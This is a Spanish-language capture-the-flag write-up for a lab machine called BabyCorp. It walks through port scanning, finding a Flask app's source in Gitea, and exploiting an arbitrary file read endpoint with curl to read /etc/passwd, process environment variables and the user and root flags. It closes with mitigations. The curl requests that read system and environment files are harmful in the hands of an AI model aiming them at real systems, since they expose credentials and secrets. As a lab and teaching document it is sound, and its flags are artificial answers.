## Información General

| Campo             | Valor                                      |
| ----------------- | ------------------------------------------ |
| Máquina           | BabyCorp                                   |
| Plataforma        | TheHackersLabs                             |
| IP objetivo       | 192.168.241.205                            |
| Sistema operativo | Debian 12 (OpenSSH 9.2p1 Debian 2+deb12u9) |
| Dificultad        | Facil/Medio                                |
| Fecha             | 14/12/2026                                 |
| Objetivo          | Flags `user.txt` y `root.txt`              |

---
## Resumen del Ataque

La máquina expone cinco servicios. En el puerto 3000 hay una instancia de Gitea con un repositorio que contiene el código fuente de la aplicación Flask que corre en el puerto 5000. Ese código revela el endpoint `/api/load-file`, vulnerable a lectura arbitraria de ficheros, que acepta una ruta arbitraria por POST y devuelve el contenido del fichero. Esto permite leer cualquier archivo del sistema, incluidos `/proc/self/environ`, la flag de usuario y la flag de root, porque el proceso de la aplicación se ejecuta como `root`.

---
## Técnicas Usadas

- Enumeración de puertos y servicios (Nmap)
- Enumeración de repositorios expuestos en Gitea
- Análisis de código fuente
- Local File Inclusion / Arbitrary File Read (CWE-22)
- Peticiones HTTP con Curl al endpoint vulnerable
- Decodificación Base64

---
## Desarrollo

1. Escaneo de puertos

```
sudo nmap -p- -sS -open --min-rate 5000 -vvv -n -Pn -oN port 192.168.241.205
```

![](images/IMG-20261215101946007.png)

2. Detección de versiones

```
nmap -p 22,3000,3306,5000,9000 -sC -sV -oN allport 192.168.241.205
```

![](images/IMG-20261215101946102.png)
![](images/IMG-20261215101946165.png)

El puerto 3000 es una instancia de Gitea. El 5000 es una aplicación web Flask con Werkzeug. El 3306 pide autenticación y el 9000 no se identificó.

3. Enumeración de Gitea

Encontramos el repositorio **wvverez/BabyCorp-Web-Project**, que contiene una aplicación Python.

```
http://192.168.241.205:3000/
```

![](images/IMG-20261215101946202.png)

![](images/IMG-20261215101946260.png)

4. Análisis del código fuente

En `app.py` vemos que es la aplicación que corre en el puerto 5000. Entre las rutas, destaca la siguiente:

![](images/IMG-20261215101946289.png)

encontramos un endpoint `/api/load-file`

![](images/IMG-20261215101946336.png)

El parámetro `file` se pasa directamente a `open()` sin validación. No hay ninguna restricción de directorio.

5. Lectura de `/etc/passwd`

```
curl -s -X POST 'http://192.168.241.205:5000/api/load-file' -F 'file=/etc/passwd'
```

![](images/IMG-20261215101946399.png)

La respuesta viene en Base64. Para decodificarla:

```
curl -s -X POST 'http://192.168.241.205:5000/api/load-file' -F 'file=/etc/passwd' | tr -d '{}"' | tr ':,' ' ' | awk '{print $2}' | base64 -d
```

![](images/IMG-20261215101946447.png)

Usuarios con shell interactiva: `root`, `babydev`, `softwaredepartment`, `git` y `dev_wvverez`.

6. Lectura de variables de entorno del proceso

```
curl -s "http://192.168.241.205:5000/api/load-file" -X POST -H "Content-type: application/x-www-form-urlencoded" -d 'file=/proc/self/environ' | jq '.content' | tr -d '"' | base64 -d
```

![](images/IMG-20261215101946479.png)

Las variables confirman que el proceso se ejecuta como `root` (`USER=root`, `HOME=/root`). Por eso el LFI puede leer cualquier fichero del sistema.

7. Flag de usuario

```
curl -s -X POST --data-urlencode 'file=/home/dev_wvverez/user.txt' http://192.168.241.205:5000/api/load-file 
```

![](images/IMG-20261215101946518.png)

```
echo "VEhMe3d2djNyM3pfdGgzX2cwNHR9Cg==" | base64 -d          
```

![](images/IMG-20261215101946555.png)

8. Flag de root

```
curl -s -X POST --data-urlencode 'file=/root/root.txt' http://192.168.241.205:5000/api/load-file 
```

![](images/IMG-20261215101946599.png)

```
echo "VEhMe2RqYWJuZGthc2JuRmZhZmhhZmFnaGRoMThiZGFqa2RiYXNkYmFzYWhzZGJnaGFqc2JkYWhzZGphc2R9Cg==" | base64 -d
```

![](images/IMG-20261215101946636.png)

---
## Lecciones Aprendidas

- Un repositorio público con código de la aplicación en producción es un hallazgo de alto valor: permite auditar la lógica sin tocar la aplicación.
- Cualquier parámetro que se pasa directamente a `open()` es una vulnerabilidad de lectura arbitraria si no se valida.
- Leer `/proc/self/environ` es una forma rápida de confirmar el usuario con el que corre el proceso y detectar secretos en variables de entorno.
- Que la aplicación corra como root convierte un simple LFI en compromiso total del sistema.

---
## Medidas de Mitigación

- **No aceptar rutas del usuario**. Si es imprescindible, usar una lista blanca de ficheros permitidos o un identificador que se resuelva en el servidor.
- **Normalizar y validar la ruta**. Resolver con `os.path.realpath` y comprobar que queda dentro de un directorio base fijo.
- **Ejecutar la aplicación con un usuario sin privilegios**, nunca como root.
- **No publicar en repositorios accesibles** código con rutas o lógica sensible, ni credenciales en el historial.
- **Restringir Gitea** a usuarios autenticados si el contenido no debe ser público.
- **Revisar la exposición de puertos**: MariaDB no debería ser accesible desde la red, y los servicios de desarrollo (puerto 5000, 3000) deberían estar detrás de un proxy o de una red interna.

